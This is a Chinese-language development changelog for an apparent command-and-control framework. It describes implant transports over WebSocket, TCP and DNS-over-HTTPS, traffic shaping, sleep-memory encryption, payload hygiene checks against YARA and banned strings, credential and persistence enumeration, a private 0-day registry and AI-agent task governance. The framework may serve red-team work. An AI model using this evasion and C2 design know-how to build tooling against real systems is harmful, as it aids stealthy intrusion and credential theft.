    新增 `c2ctl server-key status|prepare|sign|activate|retire`（`sign` 为离线
    冷端私钥签名，可直接输出或写入 `--out`；`activate` 支持 `--signature-file`
    或 `--key` 本地签名）；Connect-JSON 桥已映射 4 个新 RPC，非 operator 角色矩阵
    保持拒绝。
  - 第三批（平台更新收口，2026-12-29）：
    - WebSocket 直连载体：网关 `internal/gateway/ws.go` 在植入体 HTTP 同端口提供
      RFC6455 `/v1/ws`——二进制帧首字节动作前缀 `0x01`+`HandshakeMessage`、
      `0x02`+uint16BE(`transportID` 长度)+`transportID`+`SealedEnvelope`，响应首字节
      `0x00` 成功 / `0x01` 错误；`c2ctl build`/`implant enroll --server-url
      ws://host:port`（或 `wss://`）即可直连，复用 Noise_IK、密钥棘轮、静态公钥
      双槽、心跳策略、PIVOT/Blob 等全部语义；`provision.ParseConfig` 接受 ws/wss
      端点；边缘回程服务端支持 `/v1/ws` 与 `/oob/` 路由（边缘 L1 的 WS 动作帧识别
      与塑形打通留待下一批）。
    - 能力包 v2（只读新增，Linux/Windows 双平台形状）：`linux.port_check`
      （`target`/`timeout_ms` 受限 TCP dial，归一化为 ENDPOINT + `CAN_REACH` 边）、
      `linux.cron`（cron/systemd/init.d/计划任务枚举，投影为 ARTIFACT
      `persistence_item` 与 EDR SecurityControl）、`linux.cred_enum`（shadow 可读性、
      SSH/历史/云凭证文件路径线索；输出脱敏、`ai_allowed:false`，投影为 SECRET
      线索）、`linux.reg`（Windows 注册表值/子键枚举，Linux 返回
      `supported:false`）；`internal/worldmodel/capability_projection.go` 对齐真实
      Workhorse 输出形状（`entries` 字符串/对象、`subkeys`/`value`/`matches`、
      `shadow_check`/`user_secret_files`/`ssh_files`）。
    - 确定性 Playbook DAG：`internal/playbook` 内置 `recon-5`
      （whoami→hostname→ps→netstat→sysinfo）、`persist-cred-audit`（users→cron→
      cred_enum 可选）、`port-probe`（需 `target`）；拓扑排序、环拒绝、
      continue/stop 策略、可选依赖等待与严格参数预检。Web `GET/POST
      /api/web/playbook`（operator 鉴权，经 `ControlService.CreateTask`，仍受策略/
      租约/审批/信封门禁，子任务共享同一 trace）。Web 会话页支持批量侦察 5 件套，
      凭据线索页可运行 Playbook。
    - 数据面与 OOB 生命周期：`GET /api/web/data-plane` 汇总 OOB offer（永不返回
      token）、Blob 传输账本、Pivot 流与出站队列；`POST /api/web/oob/offers` 签发
      带 TTL 的 offer（默认端点优先取最新 ACTIVE 监听器 URL 的 `/oob/<id>`，支持
      `base_url` 覆盖）与 `POST /api/web/oob/burn` 销毁；网关在植入体监听端口挂载
      OOB Hub（Bearer 常量时间鉴权，PUT/GET/DELETE `/oob/<transfer>/<index>`）；
      `internal/server/app.go` 每分钟清理过期 offer 并随 App 关闭退出；Blob 孤儿
      暂存清理与 `shredFile`；Pivot `Snapshot`/`CloseSession`。
    - 预检计分卡：`POST /api/web/preflight`（operator-only、参数有界、构建信号量）
      在真实临时目录跑 `go build` 并检查内嵌配置（禁止域名/字符串、私钥/高熵
      可疑字节）输出分级检查项；Web 载荷页展示预检结果；监听器塑形 Profile 编辑
      提供 Dry-Run 样本、香农熵与字段预览。
    - Analyzer v2：shadow/passwd 弱配置检测、有界 SQLite 扫描与 Windows regf hive
      解析，秘密事实脱敏后输出。
    - 世界模型增强：`StateDirty` 清理、`RecordDeceptionSignal`、
      `MergeEntities`/`SplitEntity`、`RecordTelemetry`（网关消费
      `FRAME_TYPE_TELEMETRY` 存观测；Workhorse 生产端留待下一批）。
    - 安全加固：mTLS 新增 `mcp` 角色证书，`agentd` 必须持 `role=mcp` 证书运行并
      支持 `--mcp-tls-cert/--mcp-tls-key`（非回环 `--mcp-listen` 强制 TLS）、
      `--mcp-auth-token`（HTTP/SSE Bearer）与 `--data-key-file`（静态加密
      redaction 映射）；MCP 工具输出 512KiB 上限、事件投影脱敏；AI/MCP 证书不得
      模拟 HUMAN 角色；信封风险预算/审批失效/安全控制解析纳入任务治理；redact
      密封状态（`OpenWithKey`）、AI checkpoint 与轨迹密封
      （`OpenTrajectoryWithKey`）、operator token 密封存储
      （`operator.token.sealed`）并由 shred 清理；Relay 中继深度上限 4、握手
      CIDR 校验与当前策略版本强制；OOB/Relay 常量时间 token；边缘 JA3 异步 peek
      超时；SMB 管道 deadline；Windows COFF `CallBOF`；Workhorse 持久化已采纳
      服务端公钥（`<config>.peerkey`）并保留上一公钥回退。
  - 第四批（M9 剩余项收口，2026-12-29）：
    - 边缘 L1 WebSocket 动作帧闭环：`internal/edge/gateway.go` 识别植入体
      `/v1/ws` 二进制动作帧（`0x01` 握手 / `0x02` 密封信封），以
      `Path=/v1/ws` + `X-CS-WS-Action` 经回程转交网关，网关回程接受带
      `X-CS-Backhaul-WS` 的 POST；Workhorse 边缘 WS 复用塑形编解码并按状态码
      呈现网关错误；`c2ctl build --edge-transport ws`（或 `wss`/`edge-ws`）
      生成边缘 WS 载荷。
    - TCP / DoH 载体：Teamserver 新增 `--implant-tcp-addr` 可选监听（4 字节大端
      长度前缀 + 与 WS 相同的动作帧，Workhorse `tcp://` 复用握手/轮询信封）；
      新增 `internal/dohwire` 与 RFC 8484 `application/dns-message` 入口
      `/dns-query`、`/v1/doh`（TXT `cs.doh` 问题 + EDNS0 选项 65001 分片承载，
      单帧上限 2 MiB），Workhorse `doh://`/`dohs://`/`doh+http://`（后者仅实验
      明文 HTTP）复用 `/v1/ws` 语义；边缘网关透传 DoH 请求。
    - 信标级塑形：`provision.ImplantConfig` 新增可选 `beacon_shaping`
      （`gate_key`/`version`/`spec`，与 `edge` 互斥），`c2ctl build` /
      `implant enroll --beacon-shaping` 从监听器最新 ACTIVE 塑形 Profile 与
      边缘 gate key 生成并嵌入；Workhorse 直连 HTTP/WS 按 Profile 改写
      method/path/host/header/gate token 并解包响应；网关按活跃
      `shaping_profiles` 匹配、校验 gate token 并按其路由（带
      `X-CS-Transport` 为 poll，否则为 handshake）。
    - 非均匀长尾心跳：`wire.proto` 增量 `HeartbeatPolicy.long_tail_pct=4`、
      `SetSessionHeartbeatPolicyRequest.long_tail_pct=5`（响应 6）；迁移 0014
      为 `sessions` 增加 `hb_long_tail_pct`；`internal/hbpolicy` 增加
      `MaxLongTailPct=400`、`EffectiveLongTail`、`MaxInterval` 与
      `LongTailDelay(base,tail,u)=base+base*(tail/100)*u^3`；Workhorse 在抖动后
      追加长尾延迟，窗口外仍跳到下一开窗；`lifecycle` 期望间隔、任务 deadline
      与超时探测均按 `MaxInterval` 计算；`c2ctl sessions heartbeat --long-tail`；
      Web 会话概览、列表标记与 `HeartbeatPolicyDialog` 支持长尾。
    - OOB 自动交接进任务引擎：`wire.proto` `BlobInitAck` 增量字段 10–14
      （`oob_endpoint/oob_token/oob_chunk_size/oob_chunk_count/oob_transfer_id`）
      与 `BlobFinalize.oob_key=3`；`control.proto` 监听器 `prefer_oob`，迁移
      0015 为 `listeners` 增加 `oob_handoff`，`c2ctl listener create/update
      --prefer-oob`。Teamserver `--oob-handoff-bytes`（默认 1 MiB，负数关闭）
      配置 `blobxfer.ConfigureOOB`：结果超过阈值或监听器偏好时在
      `BlobInitAck` 返回临时 OOB offer（默认 30 分钟 TTL）；Workhorse 用随机
      32 字节 key 以 XChaCha20-Poly1305 密封每片并带 Bearer PUT 到
      `/oob/<id>/<index>`，最终 `BlobFinalize{oob_key}`；`blobxfer` 从
      `oob.Hub` 取回解密、校验大小/SHA-256 后经 `task.Engine.HandleResults`
      提交并核销 offer；上传失败自动回退带内分片路径。Hub 增加
      `HasTransfer`/`FetchChunks`。
    - 睡眠内存保护与睡眠混淆：Windows `protectSensitiveBytes` 使用
      `VirtualProtect(PAGE_READWRITE)` + `VirtualLock`，释放时清零后
      `VirtualUnlock` 并恢复保护；`implant/workhorse/sleepmask.go` 在空闲睡眠前
      把 Noise 收发 CipherState 密钥/nonce、静态密钥、对端/边缘公钥及待发
      ring 载荷用 XChaCha20-Poly1305 密封到受保护临时内存并零化原字段，唤醒
      解密重建；篡改检测失败或恢复失败时清零并重置 transport。
  - 操作面：`c2ctl sessions ls` 末尾追加 `EPOCH`/`WINDOW` 列（`SLEEP` 为生效值）；
    新增 `c2ctl sessions heartbeat <sid> [--sleep N] [--jitter P] [--work-window
    SPEC] [--long-tail PCT] [--clear]`；Web 会话概览显示工作窗口、密钥代次、
    长尾比例与「策略覆盖」标记，并新增「心跳策略」对话框
    （`components/HeartbeatPolicyDialog.tsx`）设置/清除覆盖；Connect-JSON 桥
    `web.go` 已映射该 RPC。
  - 测试：`internal/hbpolicy`（语法/时区/窗口边界/跨日 `ActiveElapsed`/覆盖）；
    `internal/gateway/rekey_test.go`（epoch 解析全分支、阈值通知、策略帧 generation
    增量与清除/新 transport 重发）；`internal/lifecycle`（窗口外不 offline、开窗后
    grace 收敛、假时钟）、`internal/task/heartbeat_window_test.go`（有效心跳
    deadline、窗口外顺延、`ProbeOverdue` 仅累计窗口内时长）、
    `internal/worldmodel/rekey_test.go`（重协商不重复 `session.online`）与
    `internal/provision` 重协商配置往返；`implant/workhorse/heartbeat_policy_test.go`
    与 Linux e2e `TestM9HeartbeatWorkWindow`、`TestM9SessionRekeyServerTrigger`、
    `TestM9SessionRekeyImplantTrigger`；`internal/serverkey` 规范化消息与验签、
    `internal/server/control_m9_keys_test.go`（单密钥旧格式迁移、pending 不参与
    握手、错误签名/缺失冷端不改状态、持久化重载、宽限/活动会话/force 退役与
    私钥清除、RPC 审计/outbox/角色拒绝）、`internal/gateway/rekey_test.go`
    （双槽握手选择与 `ServerKeyUpdate` 帧）、`internal/provision` 新字段往返与
    校验、`implant/workhorse/server_key_update_test.go`（验签采纳/重放/无冷端
    拒绝）与 Linux e2e `TestM9ServerKeyRotation`（Linux 交叉编译校验，未在本机
    运行）；本机 Windows 真机冒烟验证服务端触发 epoch 1→2（单会话、单
    `session.online`、重协商后 `linux.whoami` COMMITTED）、工作窗口冻结
    `last_seen` 但保持 `ONLINE`、开窗恢复与 `--clear`；以及 prepare→离线 sign→
    activate 后既有会话自动采用新静态公钥并 rekey 到 epoch 2、新载荷配置嵌入
    epoch 2/新公钥/冷端公钥并正常上线、`retire 1` 后旧公钥配置握手 401。
  - 边界：M9 所辖传输隐蔽项（HTTP(S)/边缘/管道/P2P、WS、TCP、DoH、信标塑形、
    心跳工作窗口与长尾、密钥棘轮、服务端静态公钥双槽换代、OOB 自动交接、睡眠
    内存保护/混淆）均已落地；冷端签发仍由离线 `c2ctl server-key sign` 完成
    （Teamserver 只持公钥）；旧公钥退役后仍依赖它的离线植入体无法回连，宽限期
    需覆盖离线回连窗口；植入体把采纳的新静态公钥持久化到 `<config>.peerkey`
    （并保留上一公钥回退）；Windows 睡眠保护为进程内 VirtualLock + 临时加密
    （Go Ghost 档新增 waitable timer + 事件门控与定时密钥轮换），不等同于全
    代码段 Ekko/Foliage 定时器加密；原生 Stage-0→Stage-1→Go 核心链已由
    `c2ctl build --ghost-native` 接通（核心仍经临时文件启动）；`FRAME_TYPE_TELEMETRY` Workhorse 生产端与任务级限速/速率锁已在 M11
    第五批补齐；`doh+http://` 仅用于实验/测试（生产应使用 `doh://`/`dohs://`
    经 HTTPS）。
- **M10 治理化 Playbook、AI 运行态、凭据金库与工厂/解析深化（2026-12-29，部分完成）**：
  - Playbook 持久化与治理：`internal/playbook` 新增持久化仓库（迁移 0016
    `playbooks`/`playbook_runs`，内置不可变、自定义可 Upsert/Delete，启动加载校验）；
    `control.proto` 增量 RPC `ListPlaybooks/GetPlaybook/UpsertPlaybook/DeletePlaybook/
    RunPlaybook/ListPlaybookRuns`（管理接口 operator-only；MCP 角色仅允许
    `ListPlaybooks`/`RunPlaybook`），Connect-JSON 桥与 `c2ctl playbook
    list/get/put/delete/run/runs` 对等。步骤参数支持严格白名单模板
    `{{params.NAME}}`、`{{steps.NODE.task_id}}`、`{{steps.NODE.state}}`（NODE 必须为
    上游节点，调用方传入值永不二次展开，模板辅助参数不回传给能力）；执行统一经
    `executePlaybook → CreateTask`，每步保持 trace 关联，运行落库并在同一事务写
    `playbook.run` 审计/outbox 与每步 `playbook.step.*` 审计/outbox；Web
    `GET/POST /api/web/playbook` 保留并改为共享同一执行路径，新增
    `GET /api/web/playbook/runs`。
  - MCP/AI 治理：`internal/mcp` 新增 `list_playbooks`/`propose_playbook`（角色过滤、
    参数 Schema 校验/脱敏还原、AI_AGENT 归属、无 force）、`mcp.StaticToolCatalog`
    与 `/api/web/ai-runtime` 只读运行态快照（AI 任务、按 trace 聚合轨迹、AI
    Playbook 运行、AI 审计、MCP 静态/能力工具面、脱敏契约）；GovernanceView 仅在
    检测到 AI 活动时显示「AI 运行态」抽屉（无 LLM/agentd 时不显示噪音），纯手工
    路径与零 LLM 约束不变。
  - Web 凭据金库：迁移 0017 `credential_vault`；`/api/web/vault/*` 提供二次解锁
    （token 模式复核操作员令牌，mTLS 模式显式 `confirm=UNLOCK`）、5 分钟解锁令牌、
    凭据列表/新建/查看密文（`X-Vault-Unlock` 必需）/删除/上锁；密文经信封 vault
    DEK（无信封时 token 派生密钥）密封，仅在 reveal 时解密，审计/outbox/响应不
    含明文；VaultView「凭据线索」升级为加密凭据金库 UI（默认遮罩、30 秒自动隐藏、
    复制后 30 秒覆写剪贴板、二次解锁与立即上锁）。
  - BuildFactory 深化：`template.name: c-stage0|asm-stub` 原生 C/ASM 模板构建
    （嵌入配置、seed pad、本机交叉编译器、preflight/沙箱/谱系/回滚），
    `hygiene.yara_rules` 私有 YARA 子集引擎与 `preflight.yara` 评分卡，
    `verification.behavior` 行为标记/禁词/时长预算与 `verification.behavior`
    评分卡。
  - Analyzer 深化：新增 AD JSON / LDIF、云 IAM JSON、AWS 凭据 CSV 解析器
    （`ad-json`/`ad-ldif`/`cloud-iam`/`cloud-credentials-csv`），映射为
    `ad_user`/`ad_group`/`cloud_principal`/`cloud_role`/`cloud_policy` 锚点与
    `MEMBER_OF`/`VALID_ACCESS` 边；凭据字段仅以 `secret_sha256` 脱敏事实输出，
    明文不落 GraphDiff；经现有 `ApplyGraphDiffTx` 原子入世界模型并可被
    `internal/report` 读取。
  - 测试与边界：`internal/playbook`（模板白名单/辅助参数消费/持久化/审计
    outbox/内置不可变）、`internal/server/control_m10_test.go`（RPC/角色矩阵/AI
    硬拒/人工审批/模板落库）、`webplaybook_test.go`、`webvault_test.go`、
    `webairuntime_test.go`、`internal/mcp`（Playbook 角色过滤与提议）、
    `internal/buildfactory/m10_factory_test.go`（C/ASM 真机编译与运行、YARA、
    行为评分卡）、`internal/analyzer/parsers_ad_cloud_test.go`。M10 其余项
    （WebGL 拓扑、真实云 API 采集、多代理池与轨迹回放、LLVM 编译期多态、KVM
    回归等）仍待后续。
  - M10 后续深化（2026-12-30）：Analyzer 新增源码/配置/IaC 深度审计解析器（`parsers_config_audit.go`）：对 UTF-8 产物执行有界 YAML 多文档解析（最多 64 文档）与高信号规则匹配，覆盖 Kubernetes（特权容器/提权/root 用户/危险能力/hostNetwork/hostPID/hostIPC/hostPath/通配 RBAC）、Docker Compose（privileged/host 网络/host PID/docker.sock 挂载/危险能力/root 用户）、Dockerfile（USER root、--privileged、远程 ADD）、SSH 配置（PermitRootLogin/空密码/密码认证/禁公钥/协议 v1/X11）、TLS/nginx 配置（禁用校验、InsecureSkipVerify、rejectUnauthorized=false、NODE_TLS_REJECT_UNAUTHORIZED=0、弱 TLS 协议、autoindex/server_tokens）与源码危险 API（subprocess shell=True、os.system、pickle.loads、chmod 777）；命中输出 `SECURITY_CONTROL` + `config_misconfig` 脱敏事实（仅规则/严重级别/资源/行号，不落原始值），同时保留通用秘密扫描，detector 区分 `iac-audit`/`source-audit`/`config-audit`；无命中保持 `text-secrets`。单测 `internal/analyzer/parsers_config_audit_test.go` 覆盖 SSH/TLS、源码、Compose/Kubernetes 多文档、秘密不泄漏与干净文本回退。
  - M10 后续深化（2026-12-30）：武器库 / 私有 0-day 指纹注册中心落地。新增 `proto/cyberstrike/v1/arsenal.proto`（`ArsenalEntry`/`ArsenalMatch` 等）与 `ControlService` 增量 RPC `ListArsenalEntries`/`UpsertArsenalEntry`/`DeleteArsenalEntry`/`MatchArsenal`（Connect-JSON 映射，`c2ctl arsenal list/upsert/delete/match`，治理视图新增「武器库」标签页）；`internal/arsenal` 提供条目规范化校验与确定性匹配引擎，`arsenal_entries`（迁移 0024）持久化 weapon/zeroday/fingerprint/recipe 条目、严重度、项目范围、能力契约绑定与 `match_json` 指纹规则；指纹支持世界模型实体（`entity_types`/`vrf_ids`/`anchor_type`/`anchor_contains`/`all_contains`/`any_contains`）与产物 Blob（`artifact_sha256`/`artifact_mime_contains`/`artifact_summary_contains`/`artifact_min_bytes`/`artifact_max_bytes`），`MatchArsenal` 只读求交并返回建议能力 ID（不自动创建任务，命中能力仍需经 `CreateTask` 走策略/RoE/审批/租约闸口）；写入校验能力契约存在并记录 `arsenal.upsert`/`arsenal.delete` 审计与 outbox；RBAC 为 admin-only 写入、auditor 只读、operator 禁止写入，项目范围账号仅可见/匹配绑定到自身项目的条目，全局私有条目仅非受限管理员可见。单测 `internal/arsenal/arsenal_test.go`、`internal/server/control_arsenal_test.go` 覆盖校验、世界模型/产物哈希命中、项目隔离、RBAC、审计/outbox 与 Connect-JSON。
- **M11 规模与运维（2026-12-29，第一批至第六批）**：
  - 备份与恢复：新增 `internal/backup` 与 `c2ctl backup create/verify/restore`。
    明文数据目录在线通过 SQLite `VACUUM INTO` 生成一致快照（与运行中的 Teamserver
    并存）；启用 `--passphrase-file` 信封加密的数据目录可用信封 DB DEK 打开加密
    库并在同一 VFS 下生成加密快照（附 `key_envelope.sealed` 可恢复），未提供口令时
    需显式 `--offline` 在停机状态做原始复制。归档为 gzip tar，内含 `manifest.json`
    （格式版本、时间、加密/在线标记、每个文件大小/SHA-256/权限）以及
    `teamserver.db`、密钥/PKI、`blobs/`（排除 `blobs-staging` 与临时文件）；
    `verify` 校验路径安全（拒绝绝对路径/`..`/反斜杠/符号链接/重复项）、清单完整性
    与全部摘要；`restore` 先校验后在目标父目录暂存解压并二次核验，拒绝覆盖非空目录
    除非 `--force`，全部通过后再原子替换目标目录。
  - 规模基线：新增 `internal/soak` 与 `cmd/soak`（`make soak`），在临时数据目录
    内通过真实 `worldmodel.RegisterCheckin` 注册 200 个会话、经真实任务引擎/策略
    管线并发提交 5000 个受治理任务（默认 16 worker），并通过真实 outbox
    dispatcher/projection 排空事件；输出会话/任务/outbox 计数、吞吐、P50/P95/P99
    延迟、库大小与堆占用 JSON 指标。当前 Windows 主机实测（200 会话/5000 任务/
    16 worker）：5000/5000 创建、0 失败、6400/6400 outbox 排空，约 47.5s（117.8
    tasks/s，P50 111.8ms / P95 283.7ms / P99 342.6ms）。单测
    `TestScaleBaseline200Sessions5000Tasks`（`-short` 跳过）守护该基线。
  - 多项目工作区基础：迁移 0018 新增 `projects` 表（project_id 即 VRF 命名空间），
    新增 operator-only RPC `ListProjects`/`UpsertProject`/`ArchiveProject`
    （Connect-JSON 与 `c2ctl project list/upsert/archive/unarchive` 对等）；列表
    同时发现仅隐含存在于 listeners/sessions/envelopes/canonical_nodes 的 VRF，
    显式项目支持名称、描述、`#RRGGBB` 颜色与确定性调色板；归档项目会拒绝新监听器、
    新植入体注册、新战术包络与新任务（已有会话/数据保留），解除归档后恢复。
    Web `GET/POST /api/web/projects`、`POST /api/web/projects/<id>/archive|unarchive`
    与顶栏「项目隔离色条 + 项目工作区选择器」（按项目设置 `vrfFilter`，显示
    `（已归档）`）；审计/outbox 写 `project.upsert`/`project.archive`/
    `project.unarchive`。
  - 命名操作员账户与 RBAC（M11 第二批）：迁移 0019 新增 `operators` 表（仅存
    SHA-256 令牌哈希，令牌明文只在创建/轮换时返回一次）；新增 admin-only RPC
    `CreateOperator`/`ListOperators`/`UpdateOperator`/`RotateOperatorToken`/
    `DeleteOperator`（Connect-JSON 映射、`c2ctl operator create/list/update/rotate/delete`
    对等）。`Login` 接受每账户 `csop_...` 令牌并签发携带角色与项目范围的内存会话；
    角色矩阵：`admin` 全部权限，`operator` 禁止操作员管理/策略热重载/能力发布/服务端
    密钥轮换/证书签发吊销/边缘节点与塑形发布/信封粉碎/冻结，`auditor` 仅允许只读
    RPC 与只读 Web GET（POST/PATCH/DELETE 一律 403）。旧版 gRPC 注册器挂载 token
    RBAC 一元/流拦截器，Web Connect JSON 对 token 请求执行同一方法矩阵；
    `authorizeOperatorAPI` 对 auditor 限制为 GET/HEAD。项目范围（project/VRF 列表，
    支持 `*`）在核心路径强制：`ListProjects`/`ListListeners`/`ListSessions`/`ListTasks`/
    `ListEnvelopes`/`ListApprovals`/`ListLeases`/`ListFootprints`/`ListPlaybookRuns`/
    `GetWorldGraph` 过滤到授权项目，`CreateListener`/`EnrollImplant`/`CreateTask`/
    `CreateEnvelope`/`SetSessionHeartbeatPolicy`/`CancelTask`/`CancelSessionTasks`/
    `CloseSession`/`GetTask`/`DecideApproval`/`AcquireLease`/`RenewLease`/`ReleaseLease`/
    `UpdateListener`/`DeleteListener`/`SetListenerEndpoints` 对越界项目返回
    `PermissionDenied`；禁用/改角色/改项目/改名/轮换/删除操作员会立即吊销其在线会话。
    数据面 SSE/事件与产物隔离（M11 第三批）：`projectEventFilter` 按当前账户项目
    范围过滤 Outbox：`ListEvents`、gRPC `WatchEvents` 与 Web SSE
    `/api/web/events/stream` 的补发/实时事件只送出会话、任务、监听器、包络、足迹、
    Playbook 运行、世界实体/边/观测、产物与项目事件属于授权项目的记录（全局
    操作员/服务端/保险库/Playbook 定义事件对受限账户隐藏，游标仍前进避免重复补发）；
    `GetArtifact` 按 `blobs.created_by_task_id → tasks → sessions.vrf_id` 校验项目
    归属，越界返回 `PermissionDenied`；Web 任务结果接口复用 `GetTask` 范围校验。
  - 团队实体、成员邀请与访问控制（M11 第四批）：迁移 0020 新增 `teams`、
    `team_members`、`team_invites` 表并为 `projects` 增加 `team_id`。团队
    `owner/admin/member` 角色中 owner/admin 可管理成员与邀请（仅 owner 或 admin
    账户可删除团队/授予 owner），最后一名 owner 不可移除或降级；`ARCHIVED` 团队
    拒绝新增成员、邀请与项目归属；删除团队要求无归属项目并清理成员/邀请。
    `control.proto` 增量新增 `CreateTeam`/`ListTeams`/`UpdateTeam`/`DeleteTeam`、
    `ListTeamMembers`/`AddTeamMember`/`UpdateTeamMember`/`RemoveTeamMember`、
    `CreateTeamInvite`/`ListTeamInvites`/`RevokeTeamInvite`/`AcceptTeamInvite`、
    `SetProjectTeam` 与 `Project.team_id`；Connect-JSON 桥全部映射。项目归属写审计 `project.team_assign` 与 outbox `project.team_changed`。邀请令牌
    `csinv_<64hex>` 仅在创建时返回一次（库内只存 SHA-256 哈希），默认 24h TTL、
    允许 300..604800 秒、绑定目标活跃操作员账户且一次性接受；`UpdateTeamMember`/
    `RemoveTeamMember` 与 `AcceptTeamInvite` 维护成员与项目访问并刷新在线会话。
    账户有效项目范围改为“直接项目范围 ∪ 所属团队拥有的项目”：`Login` 解析并集，
    `tokens.SetProjects` 在成员/邀请/项目归属变化后即时更新该账户在线会话，无需
    重新登录；移除成员或解除项目归属即立即收缩权限。`auditor` 仅可读
    `ListTeams`/`ListTeamMembers`/`ListTeamInvites`；团队变更处理器对只读角色再做
    一次防御性拒绝；mTLS/MCP 角色矩阵保持默认拒绝。CLI 新增 `c2ctl team
    list/create/update/delete`、`team member add/update/remove/list`、`team invite
    create/list/revoke/accept`，以及 `c2ctl project assign/unassign`（`project list`
    增加 `TEAM` 列）。Web 治理页新增「访问控制」页签（`#/governance/access`，系统
    菜单同步入口）：操作员创建/编辑/角色与项目范围/启禁用/轮换令牌/删除（一次性
    `csop_` 令牌只展示一次）、团队/成员/一次性邀请/邀请接受、项目工作区归属团队；
    `webSession` 现在返回实际账户名、角色与有效项目范围。测试覆盖
    `internal/server/control_m11_teams_test.go`（团队 CRUD/审计 outbox、成员/邀请
    哈希与一次性/过期/绑定/撤销、最后 owner 保护、项目归属授权与防越权、并集范围
    即时刷新、跨团队列表拒绝、auditor/mcp RBAC、Connect-JSON 与 Web 项目 `teamId`）。
  - 速率治理与遥测接线（M11 第五批）：迁移 0021 为 `sessions` 增加
    `traffic_blob_kbps`/`traffic_tasks_per_min`/`traffic_generation`，为
    `target_rate_locks` 增加 `window_seconds`。`wire.proto` 增量新增 `TrafficPolicy`
    消息、`ControlMessage.traffic_policy=18` 与 `TaskDispatch.interactive_boost=9`；
    `task.proto` 的 `TargetRateLock` 增加 `window_seconds=7`；`control.proto` 新增
    `ListTargetRateLocks`/`AcquireTargetRateLock`/`RenewTargetRateLock`/
    `ReleaseTargetRateLock`/`SetSessionTrafficPolicy`，`SessionSummary` 增加
    `traffic_policy=20`/`traffic_policy_generation=21`。控制面 `rate_governance.go`
    实现目标速率锁（holder 为操作员身份，密码学无关互斥；同一持有者可重取更新参数，
    其他持有者 `FailedPrecondition`，窗口预算耗尽 `ResourceExhausted`；默认窗口
    60s、TTL 600s，窗口上限 24h、TTL 上限 7d；持有者或账户管理员可续期/释放；
    审计/outbox `target_ratelock.acquire|renew|release`）。任务引擎在 `Create`
    事务内对 `capability.runtime_semantics.target_locks` 提取的 `参数名=值` 键执行
    原子校验与窗口扣减（`linux.port_check` 的 `target`、`linux.inject` 的 `pid`
    已声明 `RuntimeTargetLocks`）：存在有效锁时仅持有者可提交并计数，无锁行不受
    限制，过期锁惰性清理；幂等重放与策略拒绝不扣减；错误映射为
    `FailedPrecondition`/`ResourceExhausted`。`SetSessionTrafficPolicy` 设置/清除
    会话 Blob/OOB 上传上限（KiB/s，最大 1048576）与任务启动上限（次/分，最大
    60000），双零清除且 generation 递增，写 `session.traffic_policy` 审计/outbox；
    `ListSessions` 返回当前策略与 generation。网关新增 P0 `TrafficPolicy` 帧按
    generation 增量下发（新 transport 重发，清除下发零值）；`DispatchForSession`
    按能力 `requires_interactive_boost` 填充 `TaskDispatch.interactive_boost`。
    Workhorse 新增 `ratelimit.go`/`telemetry.go`：字节令牌桶共享限速带内 Blob 分片
    与 OOB PUT（OOB 上传保存 `oobNextChunk` 进度跨 poll 续传，限速不再阻塞轮询与
    心跳）；有界任务队列按 `tasks_per_min` 令牌桶节拍启动并定时唤醒；带
    interactive boost 的任务运行期间轮询间隔降到 100ms、结束后恢复 500ms；首个
    成功 poll 及每 15 分钟发送一次 `FRAME_TYPE_TELEMETRY` JSON（uptime/sleep/
    key_epoch/poll_count/task 完成与失败/运行与排队数/blob 待发/pivot/流量策略/
    boost），由网关既有 `persistTelemetryObservation` 写入世界模型观测。
    `auditor` 仅新增只读 `ListTargetRateLocks`，写操作处理器内再次拒绝只读角色；
    MCP/AI/builder/analyzer 保持默认拒绝；Connect-JSON 桥全部映射。CLI 新增
    `c2ctl ratelock list/acquire/renew/release` 与 `c2ctl sessions traffic`；Web
    治理页新增「速率锁」页签（`#/governance/ratelimits`，系统菜单入口），会话
    概览新增「速率策略」显示与 `TrafficPolicyDialog.tsx` 下发/清除。测试新增
    `internal/task/ratelock_test.go`、`internal/server/control_m11_rates_test.go`、
    `internal/gateway/traffic_test.go`、`implant/workhorse/ratelimit_test.go`，
    覆盖键提取、窗口/持有者/过期/幂等、会话策略 generation 与权限、Connect-JSON、
    网关 generation 重发与清除、字节/任务令牌桶、OOB/Blob 限速与遥测帧。
  - 运维韧性：OOB 持久化配额、自动备份调度、长稳 soak 与进程内冷锁解冻（M11 第六批）：
    `internal/oob` Hub 支持 `OpenHub(dir, HubOptions)` 持久化模式（每条 offer
    独立目录 `meta.json` + `chunk-<n>.bin`，元数据仅存 Bearer Token 的 SHA-256
    哈希、不落明文；Teamserver 默认使用 `<data-dir>/oob`，`--oob-max-offers`
    默认 1024、`--oob-max-total-mb` 默认 1024 控制活跃 offer 数与密文总字节，
    `Offer`/`PUT` 越界返回配额错误/413；`c2ctl oob serve --data-dir` 可持久化；
    Web 数据面返回 `oobUsage` 与每条 offer 的 `uploaded_bytes`，`/api/web/data-plane`
    与 UI 展示占用/上限/持久化状态；过期清理与远端焚毁同时删除磁盘目录）。
    `internal/backup.CreateOptions.DBKey` 支持注入已解锁信封 DB DEK（不落盘/不
    日志），Teamserver 新增 `--backup-dir`/`--backup-interval`（默认 24h）/
    `--backup-retention`（默认 7）周期自动备份到 `teamserver-YYYYMMDD-HHMMSS.tar.gz`，
    加密目录在线快照复用进程内 DEK，自动按修改时间清理超出保留数的
    `teamserver-*.tar.gz`（不触碰其他文件），关闭时等待调度协程退出；备份归档
    不包含临时 `oob/` 存储与 `blobs-staging`。`internal/soak` 新增
    `Duration`/`ProgressInterval`/`Progress`，连续模式复用同一组会话与数据库反复
    提交每轮 `Tasks` 个任务、逐轮排空 outbox、输出累计进度 JSON 与
    `Cycles`/`PeakDatabaseBytes`/`PeakHeapBytes`/`LatencySamples`（延迟样本滚动
    上限 20 万）；`cmd/soak` 新增 `--duration`/`--progress-interval`（`--timeout`
    默认在单批 5m / 连续 duration+5m 间自适应）。进程内冷锁解冻：`teamserver
    --unlock-addr 127.0.0.1:7448`（仅允许回环地址）在死手开关/`FreezeServer`
    可逆冷锁后不再退出，而是在回环 HTTP `GET /status` + `POST /unlock`
    （信封模式提交 `{"passphrase":"..."}`，明文模式提交 `{"confirm":"UNLOCK"}`）
    等待人工口令，成功后同进程重新 `server.Start` 打开同一数据目录并恢复所有
    服务，口令错误返回 401 并允许重试；`server.Start` 支持运行时
    `Config.EnvelopePassphrase` 注入（不重新读取原始口令文件）；不可逆
    `ShredEnvelope` 仍直接退出、绝不开放解锁入口；未设置 `--unlock-addr` 时保持
    原有退出行为（既有 e2e 不受影响）。测试新增 `oob_persist_test.go`、
    `backup` DBKey 在线加密快照、`backup_scheduler_test.go`（明文/加密在线、
